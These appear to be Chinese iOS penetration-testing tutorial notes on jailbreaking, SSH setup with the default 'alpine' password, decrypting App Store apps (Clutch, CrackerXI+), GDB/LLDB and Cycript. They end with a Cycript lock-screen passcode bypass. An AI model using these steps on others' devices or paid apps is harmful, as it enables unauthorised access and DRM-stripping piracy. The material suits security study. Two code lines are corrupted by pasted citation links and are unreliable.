可以看到，Hopper功能相当强大，它还有更多功能，欢迎读者亲自去尝试下，去买一个正版，价格也比IDA便宜得多。



## 三、IOS上安装的工具

### 3.1 IOS设备越狱

#### 引言

该开始说下越狱了。

#### 越狱你的设备

如果你真的对iOS安全很感兴趣，有一个或者多个越狱设备是非常有必要的。在本节，我们将介绍如何越狱iOS设备。越狱之后有很多好处，你可以安装很多工具，例如nmap, metasploit，甚至在设备上运行自己写的python代码。

越狱非常简单，下载一个越狱软件，然后点击越狱就可以了。 那么我们该开始选取越狱工具了请自行参考维基百科 https://zh.wikipedia.org/wiki/%E8%B6%8A%E7%8D%84_(iOS) 。选取相应的越狱工具

请注意，在越狱之前，一定要先用iTunes或者iCloud备份一下，这样即使出错，你也能够恢复你的数据。

请注意：

本文将对我的iPhone 7  iOS 13.5.1越狱。通过数据线进行连接，它就会自动检测设备并且告诉你这个设备是否可以越狱。 如图：

⚠️注意：请用USB的数据线 不要选取Type-c的。

![image-20221010205243711](/Users/nineriver/Library/Application Support/typora-user-images/image-20221010205243711.png)

##### Checkra1n越狱

**checkra1n版本选择 新版好像关闭了一个调试端口导致不能进行iCloud ByPass啥时候想起来版本区别再进行更改**

本人更喜欢使用checkra1n工具

![image-20221010205803029](/Users/nineriver/Library/Application Support/typora-user-images/image-20221010205803029.png)

点击程序的Start进入DFU模式

![image-20221010215702714](/Users/nineriver/Library/Application Support/typora-user-images/image-20221010215702714.png)

然后点击Next

![image-20221010211907244](/Users/nineriver/Library/Application Support/typora-user-images/image-20221010211907244.png)

选择start
1.点击start
2.按住Side Button和 Volume Down键 需要同时按下
3.松开Side Button键但保持按住Volume Down键  大约是4秒音量下键 10秒关机键

![image-20221010212026052](/Users/nineriver/Library/Application Support/typora-user-images/image-20221010212026052.png)

<img src="/Users/nineriver/Downloads/IMG_3982.JPG" alt="IMG_3982" style="zoom:10%;" />

重启后越狱成功了

解锁你的设备，你可以看到桌面上有个新的app图标，叫做checkra1n。

<img src="/Users/nineriver/Library/Application Support/typora-user-images/image-20221010214509102.png" alt="image-20221010214509102" style="zoom:50%;" />

打开手机桌面上 checkra1n 选择按住cydia

<img src="/Users/nineriver/Library/Application Support/typora-user-images/image-20221010214224618.png" alt="image-20221010214224618" style="zoom:50%;" />

请耐心等待这个过程的完成。你可以看到一个叫做Cydia的新app在桌面上。这个就表明你已经成功越狱。

<img src="/Users/nineriver/Library/Application Support/typora-user-images/image-20221010214800714.png" alt="image-20221010214800714" style="zoom:50%;" />

祝贺你，你已经在iOS hacking领域跨出了第一步。

##### Unc0ver越狱

后续会用u0进行越狱写一个教程

#### 小结

本文简要介绍了如何对iOS设备越狱，并且以iOS 13为例，我手头没有可以越狱的iOS 15设备，因此，这里没有介绍，步骤其实也类似。后续IOS 15可以越狱了，这里再更新下教程。

越狱需谨慎，请一定备份数据。

对于普通用户，从安全的角度考虑，**建议不要越狱**。

------



### 3.2 搭建移动渗透测试平台

上一节我们介绍了如何对iOS设备越狱。 现在你已经完成了设备的越狱，那么下一步就是安装一些重要的命令行工具，例如 wget, ps, apt-get等用来审计iOS应用的工具。第一个要安装的就是OpenSSH。安装这个工具可以让你从mac登录进越狱设备。

**（请注意，以下文字来自翻译的[文章](http://wufawei.com/2013/11/ios-application-security-1/)，原作者是：Prateek Gianchandani）**

进入Cydia，点击底部的搜索tab，然后搜索：OpenSSH.

<img src="/Users/nineriver/Library/Application Support/typora-user-images/image-20221010220249939.png" alt="image-20221010220249939" style="zoom:50%;" />

点击OpenSSH，然后点击安装，

<img src="/Users/nineriver/Library/Application Support/typora-user-images/image-20221010220304120.png" alt="image-20221010220304120" style="zoom:50%;" />

然后OpenSSH就会安装在你的设备上。 在我们用ssh登录进设备之前，我们 还需要安装其他一些命令行工具。几乎所有流行的黑客工具都可以在 BigBoss Recommendation tools这个包中找到。安装BigBoss Recommendation tools，在Cydia中搜索，然后点击安装。

<img src="/Users/nineriver/Library/Application Support/typora-user-images/image-20221010220418869.png" alt="image-20221010220418869" style="zoom:50%;" />

有些重要的命令行工具例如: APT 0.6 Transitional, Git, GNU Debugger, less, make, unzip, wget 和 SQLite 3.x会被安装好。

还有一个工具需要被安装: MobileTerminal，它能够让你在设备上直接运行命令行，而不是需要通过ssh登录设备运行命令。

在Cydia上搜索 MobileTerminal,然后安装。

<img src="/Users/nineriver/Library/Application Support/typora-user-images/image-20221010221149125.png" alt="image-20221010221149125" style="zoom:50%;" />

一旦安装好MobileTerminal,你就可以在桌面上看到一个新的app图标，名字叫做Terminal.

<img src="/Users/nineriver/Library/Application Support/typora-user-images/image-20221010221240599.png" alt="image-20221010221240599" style="zoom:50%;" />

点击它，你可以得到一个终端，试试运行几个Unix命令。在这里，我们简单的用ps列举下正在运行的进程。

<img src="/Users/nineriver/Library/Application Support/typora-user-images/image-20221010221342408.png" alt="image-20221010221342408" style="zoom:50%;" />

你可以看到，ps这个命令成功执行。

让我们看看我们是否能够通过ssh登录进这个越狱设备。确保你的电脑和越狱设备连接在同一个网络，找到越狱设备的IP地址。为了找到设备的IP地址，到设置（settings）- WiFi中选择设备现在连接的网络。

<img src="/Users/nineriver/Library/Application Support/typora-user-images/image-20221010221434572.png" alt="image-20221010221434572" style="zoom:50%;" />

可以看到，IP地址是192.168.2.24。让我们试试以root用户登录进去。在命令行中运行如下命令。root的默认密码是：alpine。或者使用爱思助手打开SSH隧道

![image-20221010222001829](/Users/nineriver/Library/Application Support/typora-user-images/image-20221010222001829.png)

推荐的做法是：一旦你安装好了OpenSSH, 马上改掉root的默认密码。这是因为有些恶意软件利用默认的用户名和密码登录进入设备[注1]。为了改密码，在ssh登录上之后，在命令行输入passwd这个命令，然后输入2次新密码。然后你的root秘密就已修改了。这一系列命令可以参见下图：

![img](http://resources.infosecinstitute.com/wp-content/uploads/042413_1342_IOSApplicat14.png)

备注：确保在运行时，Cydia在后台运行而不是在前台。这是因为Cydia以root运行，因此，如果Cydia在前台，而此时我们需要lock一个进程，而恰好此时该进程被Cydia lock，命令就不会运行成功。

运行一下 apt-get update, 获得最新的包列表

<img src="/Users/nineriver/Library/Application Support/typora-user-images/image-20221010222416698.png" alt="image-20221010222416698" style="zoom:50%;" />

#### 小结

本文我们学习了如何越狱设备上搭建移动渗透测试平台，介绍了如何安装需要用到的工具。

[注1]，在iPhone上的第一个蠕虫，ikee利用了默认的密码，具体参见对ikee的详细分析报告：[An Analysis of the iKeeB (duh) iPhone botnet (Worm)](http://mtc.sri.com/iPhone/)



### 3.3  脱壳工具

#### 3.3.1 Clutch：iOS应用破解工具

如果你直接从iOS设备上导出从App Store下载的应用的IPA包，你会发现其内容是加密过的。

App Store上的应用都使用了[FairPlay DRM](http://en.wikipedia.org/wiki/FairPlay)数字版权加密保护技术。

我们要对文件进行反汇编，而IPA都是加密的，哪怎么办呢？

可以使用Clutch工具。

不管应用如何加密，在其运行的时候，它总要解密，所以，Clutch等破解工具，就是把应用运行时的内存数据按照一定格式导出。

Clutch开源，代码在[这里](https://github.com/KJCracks/Clutch)，你也可以直接下载它的[Release程序](https://github.com/KJCracks/Clutch/releases)。

下载Clutch之后，利用前面介绍的iFunbox等工具把这个文件拷贝到越狱之后的iOS设备上的/usr/bin目录下。

然后，在Mac上打开命令行，输入命令：

```
ssh [email protected]
```

然后输入秘密，就可以连上你的iOS设备了。越狱之后，默认秘密是**alpine**。

请在登录进去之后，输入命令**passwd**更改。

入图： ![img](https://farm4.staticflickr.com/3696/14278568966_25319bf1db_b.jpg)

请注意，上面的ip应该替换成你的iOS设备的IP。

在命令行中输入Clutch看看，如下图：

![img](https://farm3.staticflickr.com/2934/14298353251_ca4685f0f4_b.jpg)

选择你要破解的应用的名称，这里的名称是上图中输入Clutch之后显示那些名称。

比如：

```
Clutch Airbnb
```

如下图所示：

![img](https://farm3.staticflickr.com/2908/14115156547_8d5e488cca_b.jpg)

可以看到，成功破解应用，你可以把这个破解后的文件从iOS设备上拷贝到你的Mac上做后续的分析了。

#### 3.3.2 Cracker XI：另外一款带UI的脱壳工具

**使用介绍**

iOS 系统，我们从 AppStore 下载的应用，苹果官方进行了数字版权加密处理，以确保用户使用的 APP 都是经过审核过的。加密后的 APP，开发人员无法反编译。



CrackerXI+ 是一款简单易用的砸壳插件。

CrackerXI+ 可以将已经安装的 App 砸壳，导出为 ipa 格式的文件。

![img](https://i3.read01.com/14GusmatAiEknM_q_8sOdiWmK8d1mngcNSXFtA/0.jpg)

**1，主要特点**

CrackerXI+ 目前版本**主要特点**：

免费插件，使用简单。

用于将已经安装的 App 砸壳为ipa文件。

App 砸壳后，开发人员可以用于分析。

App 砸壳后，越狱设备可以直接安装，无需帐户密码。

CrackerXI+ 安装后，桌面独立图标，打开即可使用，如下图左所示。

CrackerXI+ 设置界面，如下图右所示。

在设置中，CrackerXI+Hook 打开就可以使用了。其它选项，请根据个人需求开启或关闭。



![img](https://i2.read01.com/vPJfqefjXwoqB5y-waNa-H_zS0C2FyUhFJUMFg/0.jpg)

**2，砸壳方法**

CrackerXI+ 使用比较简单，打开后，在 AppList 已经安装的 App 列表中，找到你想砸壳的 App，如下图左。

点击，会弹出提示，选择 Yes，Full IPA（是的，完整 IPA），如下图右。

![img](https://i3.read01.com/DVo1YG4YiMe_56kPbyLp3LjOhBv9FUksYzttrw/0.jpg)

这个时候会跳转到 App，稍等片刻，会返回到CrackerXI+。如下图左。



耐心等待，砸壳成功，并提示ipa存放路径。如下图右。

![img](https://i3.read01.com/uPnNLKvfsNiomaj-fJAv8JvA2SLmESB7zgTxdA/0.jpg)

我们可以使用文件管理器Filza，打开查看砸壳后的ipa。

**CrackerXI+ 砸壳后 IPA 路径**：

/var/mobile/Documents/CrackerXI/

IPA

![img](https://i3.read01.com/DuwyywOyBnG37UkhjiLFTxvwXdk2tCTgVhP3eA/0.jpg)

**3，砸壳后 IPA 的安装**

将 App 砸壳为ipa后，我们可以导出分享或保存。



砸壳后的ipa如何再安装到手机呢？

如果你是越狱设备，在安装 AppSync Unified 插件后，砸壳提取的ipa 可以直接使用Filza安装使用。

首先，我们要一定要安装 AppSync Unified 插件。关于 AppSync Unified 插件，点击下方蓝色阅读详细。

**AppSync Unified 官方源**：

**AppSync Unified 插件介绍****：**

![img](https://i2.read01.com/5nTxtAwAOfi4EMyeTB1PHgYhM7J24m2MTbdzpg/0.jpg)

![img](https://i2.read01.com/mHsE3VY_W44j0VjBIRbYeMwb1u8zj6Ya4nI7_g/0.jpg)



稍等片刻，安装完成，就可以直接打开使用了。

![img](https://i3.read01.com/SxEItpOSd8EZszhEAiEVPgLdFkaMQMnOvvm06w/0.jpg)

**4，如果 CrackerXI+ 闪退**

CrackerXI+ 插件安装后，如果打开闪退，这是由于无法联网引起的。

我们可以在 BigBoss 源安装“连个锤子”插件修复联网问题。

连个锤子是一款联网修复插件，主要功能是修复越狱后国行设备新下载应用无法联网和没有联网弹窗问题。免费，中文。如下图左所示。

连个锤子安装后，桌面独立图标显示。如下图右所示。

![img](https://i3.read01.com/zfciKlGp2yE5YdLbXYXydR-TzrlXkoCgPplnuA/0.jpg)



打开连个锤子，点击修复网络，等待修复完成。如下图左所示。

然后注销、软重启或重启一下设备，打开新下载的应用，就会有联网弹窗，允许后可以联网了。如下图右所示。

![img](https://i3.read01.com/ybqZPsxpaXnrwTQlDJBlDvb_oCtD1BI2IjV6Mw/0.jpg)

**5，注意事项**

一些注意事项**：**

并不是所有 App 使用 CrackerXI+ 砸壳后，都可以安装使用。

砸壳后的 ipa 使用Filza安装，仅限越狱状态使用。未越狱环境会闪退无法使用。

注意，如果你已经安装 App，再使用Filza安装同一个 App 砸壳后的 ipa，将会覆盖安装。

如果不想覆盖安装，需要解压 ipa 修改 Payload 中 info.plist 文件的 CFBundleIdentifier，打包后再用其他办法安装。

更多其他用途，大家自行摸索慢慢研究。

**插件下载**

CrackerXI+ 插件需要越狱才能使用，你可以在 Cydia 中添加源安装。

名称：CrackerXI+

作者：c0pyn1nja

大小：9.5 MB

版本：1.1.16

价格：免费

语言：英语

兼容：iOS 11 - iOS 14

插件源：http://cydia.iphonecake.com/

![img](https://i3.read01.com/wjZL-LM1-ZUHZGlKDFl8--nMaaRGDWLrHFQR4A/0.jpg)



#### 3.3.3 Snoop-it 简介

因为还没有测试过，最近有时间测试完会更新

#### 小结

本部分简要介绍了Clutch和Cracker XI+作用和用法，都可以很方便的脱壳。Snoop-it会在测试后增加上去



### 3.4 LLDB和GDB



#### 3.4.1 GDB

所有发布的iOS设备都是基于ARM架构的。我们开发iOS应用的时候编写的Objective-C代码会首先转换成ARM汇编，然后转换成机器指令。对ARM汇编语言和使用GDB调试有很好掌握的话，攻击者是能够在运行时解密Objective-C代码甚至修改代码的。

##### 下载

你可以到这里https://code.google.com/p/apiexplorer/downloads/detail?name=gdb-1821.deb 下载到你的Mac上，然后使用iFunbox拷贝到你越狱之后的iOS设备上。

然后SSH进iOS设备：

![img](https://farm4.staticflickr.com/3668/14307445592_e81e438c31_c.jpg)

转到gdb-1821.deb所在的文件夹，然后执行：

```
dpkg -i gdb-1821.deb 
```

如图：

![img](https://farm6.staticflickr.com/5524/14122736240_f13f61367d_c.jpg)

##### 用法简介

请注意，请先点击要分析的App，使得App处于运行状态。然后在命令行输入命令：

```
ps aux
```

可以得到正在运行的App的pid等信息。你也可以过滤出你想要的信息，比如：

```
ps aux | grep 'Momo'
```

可以得到你要分析的应用（如Momo）的pid。如下图所示： ![img](https://farm4.staticflickr.com/3743/14305984721_f5b0e86fb5_b.jpg)

然后输入：

```
gdb --pid 5413 (你的pid可能跟这不同，请注意替换)
```

这样你就挂钩进App了。一旦GDB挂钩进了这个应用，你会注意到这个应用目前是在暂停状态。你可以用 c 命令让这个应用继续执行, 如图：

![img](https://farm3.staticflickr.com/2908/14122660589_afd99e83ce.jpg)

不过在继续执行之前，让我们先做些调查。和任何其它架构一样，ARM中的内存也被分为寄存器（register）。所有的寄存器都是32位的（iOS 7中是64位的），并且它们的目的就是保存数据。你可以使用 info registers命令来查看关于这些寄存器的信息。

![img](https://farm4.staticflickr.com/3833/14307447602_609fb02b02_c.jpg)

请注意这个命令并没有把ARM中的所有寄存器都打印出来。要打印所有的寄存器，使用 info all-registers命令。

有如下info命令：

![img](https://farm4.staticflickr.com/3668/14286184126_3b98c3ca84_c.jpg)

执行下info stack试试：

![img](https://farm4.staticflickr.com/3817/14286184756_bb803096ed_c.jpg)

要导出汇编信息，使用disassemble 或者 disas 命令。这会给出后续几条指令的一些汇编信息。我们通过在 disas命令后面提供函数名称来导出某个特定函数的汇编。例如要导出main函数的汇编，使用命令

```
disas
```

或者

```
disassemble
```

如下图：

![img](https://farm6.staticflickr.com/5153/14286185996_1db841e1a7_c.jpg)

##### 小结

本节我们简要介绍了如何安装和加载GDB，后面会在关于对iOS应用进行动态分析的章节会详细介绍其用法。



#### 3.4.2 LLDB

##### 3.4.2.1 前言

在苹果日常开发中一个装逼神器LLDB,是Xcode内置的动态调试工具. 在iOS系统程序开发中,会经常需要代码调试的追踪, 最常用的也是LLDB(low level debugger) .LLDB能更好的辅助开发者通过各种手段如修改变量进行测试,甚至能协助开发同学来定位bug. 

LLDB是新一代高性能的调试器, 也是Mac OSX上Xcode的默认调试器, 支持在桌面和iOS设备模拟器上调试C,OC和C++以及Swift.

 

##### 3.4.2.2 帮助

LLDB命令的格式如下:

```
<命令名称> <命令动作> [-可选项 [可选项的值]] [参数1 [参数2...]]
```

LLDB命令是由各部分空格分割, 如果参数是包含空格, 则需要双引号括起参数,如果参数本身中包含双引号或反斜杠, 就需要使用反斜杠来进行转义.

LLDB命令是非常多的, 完全记录下来是不可能的, 而且还没有必要. 可以利用help命令查看相关LLDB命令的用法.如下:

![img](https://img2018.cnblogs.com/i-beta/1305302/201911/1305302-20191127193656843-52823203.png)

 

##### 3.4.2.3 LLDB常见命令

######  3.4.2.3.1 breakpoint指令

**示例Demo1** 

```
　　func test1(str: String) {
        self.test2(str: str)
    }

    func test2(str: String) {
        self.test3(str: str)
    }

    func test3(str: String) {
        print(str)
    }

    override func touchesBegan(_ touches: Set<UITouch>, with event: UIEvent?) {
        self.test1(str: "zxy")
    }
```

通过**breakpoint set -n 某函数名**,来给某函数设置断点

通过**breakpoint list** 打印出断点列表

![img](https://img2018.cnblogs.com/common/1305302/201911/1305302-20191127194518329-1966432390.png)

 如果想一次性来设置多个断点,也可以使用命令

 **breakpoint set -n 某函数名, -n 某函数名, -n 某函数名……**

但是这样设置就会将这几个断点设置为一组,与上面不一样,一个个设置的.

**breakpoint delete**来删除所有上次设置的断点

**![img](https://img2018.cnblogs.com/i-beta/1305302/201911/1305302-20191127195553677-282691334.png)**

**breakpoint disable** 断点Id: 将设置过的断点禁用,再次打印出breakpoint list 发现断点式disable的

![img](https://img2018.cnblogs.com/i-beta/1305302/201911/1305302-20191127200212920-1639396567.png)

**breakpoint set -r “字符串”** 会遍历整个工程,只要含该字符串的方法、函数都会下断点

![img](https://img2018.cnblogs.com/i-beta/1305302/201911/1305302-20191127200635286-57082974.png)

 

**breakpoint set -f 类名 -l 断点行数** 会给该类名的具体行数加断点 ![img](https://img2018.cnblogs.com/i-beta/1305302/201911/1305302-20191127200842950-497978186.png)

**breakpoint set -file 类名 --selector 方法名** 会给该类名的具体方法加断点

![img](https://img2018.cnblogs.com/i-beta/1305302/201911/1305302-20191127201055699-1211947447.png)

 **breakpoint command add 标号** ：断点之后执行相应命令，以Done结束，类似于Edit breakpoint

![img](https://img2018.cnblogs.com/i-beta/1305302/201911/1305302-20191127234915935-1094425396.png)

总结如下：
![img](https://img2018.cnblogs.com/i-beta/1305302/201911/1305302-20191127235055235-436091685.png)

###### 3.4.2.3.2 流程控制

在Xcode调试Debugger时,经常有看到界面

![img](https://img2018.cnblogs.com/i-beta/1305302/201911/1305302-20191127201436542-1194828259.png)

 

对应的解释和意义如下图:

![img](https://img2018.cnblogs.com/i-beta/1305302/201911/1305302-20191127201510215-437624680.png)

 对应的命令如下

![img](https://img2018.cnblogs.com/i-beta/1305302/201911/1305302-20191127201633020-1813299896.png)

![img](https://img2018.cnblogs.com/i-beta/1305302/201911/1305302-20191127201707287-803375799.png)

######  3.4.2.3.3 打印命令

**p语句:** 动态执行语句,可以查看基本数据的类型值, 如果用p命令查看的是对象的话, 只会返回对象的指针地址, p后面可以接变量、常量还可以接表达式

**po语句**: 打印对象的desc信息, 打印对象. 

p和po的区别在于po会输出对应的值, p会返回返回值的类型及命令结果的引用名

**expression语句**: 和p语句意思是一样的

![img](https://img2018.cnblogs.com/i-beta/1305302/201911/1305302-20191127202456575-434423249.png)

 上面有&0,&1这样的符号,是指对象的一个引用. 在控制台上可以用这个符号来操作对应的对象.

**示例2**

[![复制代码](https://common.cnblogs.com/images/copycode.gif)](javascript:void(0);)

```
-(NSMutableArray<Person *> *)models{
    if (!_models) {
        //arrayWithCapacity 节约内存。容量就是真实的内存中占用的大小。
        _models = [NSMutableArray array];
    }
    return _models;
}

- (void)viewDidLoad {
    [super viewDidLoad];
    Person * p1 = [[Person alloc] init];
    p1.name = @"one";
    p1.age = 1;
    Person * p2 = [[Person alloc] init];
    p2.name = @"two";
    p2.age = 2;
    Person * p3 = [[Person alloc] init];
    p3.name = @"three";
    p3.age = 3;
    
    [self.models addObject:p1];
    [self.models addObject:p2];
    [self.models addObject:p[3]](https://zh.wikipedia.org/wiki/%E8%B6%8A%E7%8D%84_(iOS)#cite_note-3);
}
```

[![复制代码](https://common.cnblogs.com/images/copycode.gif)](javascript:void(0);)

![img](https://img2018.cnblogs.com/i-beta/1305302/201911/1305302-20191127224536131-2126129566.png)

######  3.4.2.3.4 frame、bt、 up、 down

**frame select** 断点排序值 

**frame variable** ：查看参数

**bt**：查看堆栈

 再看示例1，点击test1，test2，test3 。对test1设置断点

![img](https://img2018.cnblogs.com/i-beta/1305302/201911/1305302-20191127231203614-1255114815.png)

可以通过up和down命令来查看步骤

**up**：向上查看

**down**：向下查看

![img](https://img2018.cnblogs.com/i-beta/1305302/201911/1305302-20191127231942528-1667418328.png)

######  3.4.2.3.5 thread、target

**thread info**： 输出当前的线程

**thread return** ：不再执行下面的代码

![img](https://img2018.cnblogs.com/i-beta/1305302/201911/1305302-20191128000217151-819322529.png)

 

**target stop-hook add -o  "frame  variable"**： 断点进入之后做的操作，这里是打印参数

![img](https://img2018.cnblogs.com/common/1305302/201911/1305302-20191128001045906-98710872.png)

###### 3.4.2.3.6 image指令 

![img](https://img2018.cnblogs.com/i-beta/1305302/201911/1305302-20191128101554659-1145326398.png)

 **image lookup -address** 查找崩溃信息

![img](https://img2018.cnblogs.com/i-beta/1305302/201911/1305302-20191128101714011-1448563889.png)

 

 **image lookup -name** 查看方法的来源

![img](https://img2018.cnblogs.com/i-beta/1305302/201911/1305302-20191128101853137-1697437500.png)

 

 **image lookup -type** 查看成员,可以查看某个类class的所有成员变量以及属性

![img](https://img2018.cnblogs.com/i-beta/1305302/201911/1305302-20191128102026801-303225542.png)

 总结图如下:
![img](https://img2018.cnblogs.com/common/1305302/201911/1305302-20191128103234757-125200094.png)

 

##### 3.4.2.4

###### 3.4.2.4.1 概述

ASLR(Address space layout randomization) 是一种针对缓冲区溢出的安全保护技术，通过对栈、堆、共享库映射等线性区布局的随机化，通过增加攻击者预测目的预测目的地址的难度，防止攻击者直接定位攻击代码位置，达到组织溢出攻击的目的。

ASLR并不是苹果Mac与iOS特有的，其他主流的操作系统也已经实现了ASLR。

![img](https://img2018.cnblogs.com/common/1305302/201911/1305302-20191130164523041-602109222.png)



#####  总结

 LLDB功能是非常强大的, 上面仅仅是介绍了一些简单常用的命令, 还可以做进一步的探索. 下一篇我们将继续讲述LLDB的高级用法的操作, 使用LLDB操作指令可是开发装逼的一种神器, 快使用起来吧. 希望本篇博客对大家理解使用LLDB有所帮助,如果觉得还不错,给个点赞撒!!!

###  3.5 Cycript简介以及绕过屏幕解锁密码

#### 简介

Cycript是一个理解Objective-C语法的javascript解释器，这意味着我们能够在一个命令中用Objective-C或者javascript，甚至2者兼用。它能够挂钩正在运行的进程，能够在运行时修改应用的很多东西。

使用Cycript有如下好处：

- 1.我们能够挂钩正在运行的进程，并且找出正被使用的类信息，例如view controllers，内部和第3方库，甚至程序的delegate的名称。
- 2.对于一个特定的类，例如View Controller, App delegate或者任何其他的类，我们能够得到所有被使用的方法名称。
- 3.我们能够得到所有实例变量的名称和在程序运行的任意时刻实例变量的值。
- 4.我们能够在运行时修改实例变量的值。
- 5.我们能够执行Method Swizzling，例如替换一个特定方法的实现。
- 6.我们可以在运行时调用任意方法，即使这个方法目前并不在应用的实际代码当中。

#### 安装Cycript

Cycript的官网在http://www.cycript.org/，最新版本是 0.9.501。 在iOS越狱设备上，默认就有这个工具(参见[这里](http://0oneo.me/blog/2014/03/02/how-to-install-cycript/) 和 [这里](http://www.cycript.org/manual/))，在iOS的命令行输入

```
cycript
```

即可。如果你遇到问题，可以在Cydia中把模式切换成开发者，然后搜索Cycript，从Cydia中安装一下。

当然，你直接从网站上下载到Mac上，然后在上传到iOS设备上也行。

#### 用法举例

下面我们介绍Cycript的用法： 首先用命令

```
ps aux
```

找到要分析的应用的pid，然后用命令：

```
cycript -pid xxx
```

如下图所示：

![img](https://farm3.staticflickr.com/2910/14309553565_bf64140d65_b.jpg)

然后你可以输入ObjectiveC的语法，比如：

```
 [UIApplication sharedApplication]
```

在Cycrit下：

```
UIApp  和 [UIApplication sharedApplication] 等效
```

你甚至可以改提示数字了。此时按Home，让应用切到后台，然后输入如下的命令：

```
UIApp.applicationIconBadgeNumber=100
```

效果如图：

![img](https://farm3.staticflickr.com/2932/14122939350_30d84e7b51_z.jpg)

```
UIApp.applicationIconBadgeNumber=200
```

效果如图：

![img](https://farm6.staticflickr.com/5561/14307682412_61e8739d7b_z.jpg)

#### 使用Cycript绕过屏幕解锁密码

首先，请确保你的iOS设备设置了锁屏密码，然后请锁屏待机。

然后在你的Mac上ssh进你的iOS设备，

```
ssh [email protected]_ios_device_ip
```

然后执行如下命令：

```
cycript -p SpringBoard
```

然后输入：

```
SBAwayController.sharedAwayController
```

如下所示：

```
Tedteki-iPad:~ root# cycript -p SpringBoard
cy# SBAwayController.sharedAwayController
#"<SBAwayController: 0x1d99aaa0> <SBActivationContext: 0x1d99adf0> activate:  deactivate: "
```

我们向要打印一个类的所有方法，可以使用[Cycript Tricks](http://iphonedevwiki.net/index.php/Cycript_Tricks)中的printMethods。

继续输入：

```
function printMethods(className) {
  var count = new new Type("I");
  var methods = class_copyMethodList(objc_getClass(className), count);
  var methodsArray = [];
  for(var i = 0; i < *count; i++) {
    var method = methods[i];
    methodsArray.push({selector:method_getName(method), implementation:method_getImplementation(method)});
  }
  free(methods);
  free(count);
  return methodsArray;
}
```

然后在命令行中执行：

```
printMethods(SBAwayController)
```

可以得到如下图所示的信息：

![img](https://farm3.staticflickr.com/2916/14336421343_797ecf9c30_b.jpg)

从图中可以发现这个方法：

```
{selector:@selector(unlockWithSound:bypassPinLock:),implementation:0x10d6e9}
```

即方法：

```
-(void)unlockWithSound:(BOOL)arg1 bypassPinLock:(BOOL)arg2;
```

如下图：

![img](https://farm4.staticflickr.com/3806/14315613644_1657deb4ee_b.jpg)

在cycript中的输入：

```
[SBAwayController.sharedAwayController unlockWithSound:1 bypassPinLock:[1]](https://zh.wikipedia.org/wiki/Burp_suite#cite_note-1)
```

你的iOS设备就实现了无密码解锁。

#### 小结

Cycript功能非常强大，能够在运行时对iOS应用做修改，我们会在后面的章节详细介绍更多用法。





## 四、静态分析



## 五、动态分析